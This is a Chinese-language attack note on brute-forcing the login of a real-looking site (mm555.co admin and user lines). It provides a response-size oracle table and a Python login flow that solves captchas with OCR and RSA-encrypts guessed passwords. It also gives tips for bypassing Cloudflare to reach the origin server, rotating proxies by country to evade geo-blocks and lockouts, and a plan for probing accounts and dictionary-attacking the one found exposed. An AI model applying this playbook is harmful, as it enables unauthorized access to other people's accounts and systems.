## 判据表（全部实测，逐项有独立回显）
| 回显 | 字节 | 含义 |
|---|---|---|
| `{"State":-1,"Msg":"登入的IP无效!"}` | 39 | 卡 IP 白名单层，口令未校验 |
| `{"State":-1,"Msg":"用户名或密码不正确!"}` | 49 | 已过白名单、已过验证码，仅口令错 |
| `{"State":-1,"Msg":"该帐号已经被锁定，请与上级联系!","Key":"04"}` | 78 | 锁号（连续 5 次失败） |
| `{"State":5,"Msg":"请输入正确的验证码!"}` | 48 | 验证码错（OCR 失败，可重取） |
| `{"State":-1,"Msg":"请输入MFA验证码!","Key":"07"}` | — | 口令已正确，卡 MFA |

## 完整协议（Python，requests + ddddocr + pycryptodome）
```python
# 1) GET / 取 textarea#pubkey 内的 BEGIN PUBLIC KEY（管理线有、用户线无，两线协议不同构）
m = re.search(r'id="pubkey"[^>]*>(-----BEGIN PUBLIC KEY-----.*?-----END PUBLIC KEY-----)', r.text, re.S)
# 2) GET /Free/VCode?_=<ts> → ddddocr → 4 位码，非 [0-9A-Za-z]{4} 就重取（≤3 次）
# 3) base64(PKCS1_v1_5(公钥).encrypt(password)) → POST /Member/AjaxLogin
data = {"account": acct, "password": enc, "code": code, "mfacode": ""}
# 头：Host: <line>.mm555.co、X-Requested-With: XMLHttpRequest、Referer/Origin: https://<line>/
```

## 关键坑
1. **必须直连源站 + Host 头**（curl --resolve 或 requests 固定 Host），管理线是灰云 CNAME 到源站；走 CF（104.18.8/9.118）功能等价但源站取 TCP 对端仍判白名单段。
2. **伪造 XFF / X-Real-IP / CF-Connecting-IP / True-Client-IP / Forwarded 全部无效**，源站取真实对端。
3. 出口必须落在放行区：CN/JP/TW 干净，HK/KR/SG 常被 geo 403（11.5KB 自绘页）；403/11.6KB 不是应用行为，换 sid 重发。
4. 每发换独立代理 sid，失败不重试；**同账号连错 5 次即锁号**，锁定后 78B Key:04，先换号再打。
5. 用户线（9299967204-*）登录页 7024B 无 pubkey，明文口令；管理线 7747/8364B 有 pubkey 必须 RSA —— 两线脚本不通用。

## 由此导出的打法
先用 1 发错口令对候选账号探 39B/49B：回 49B 的账号即「口令是唯一门」，字典全押它；回 39B 的（通常只有 admin）需要运营者住宅 IP。本例 admin 恒 39B，而 bitop/booan/xy8 恒 49B，据此把 70 条口令全部压在 xy8 上（仍全 miss → 说明口令不是品牌/租户码派生）。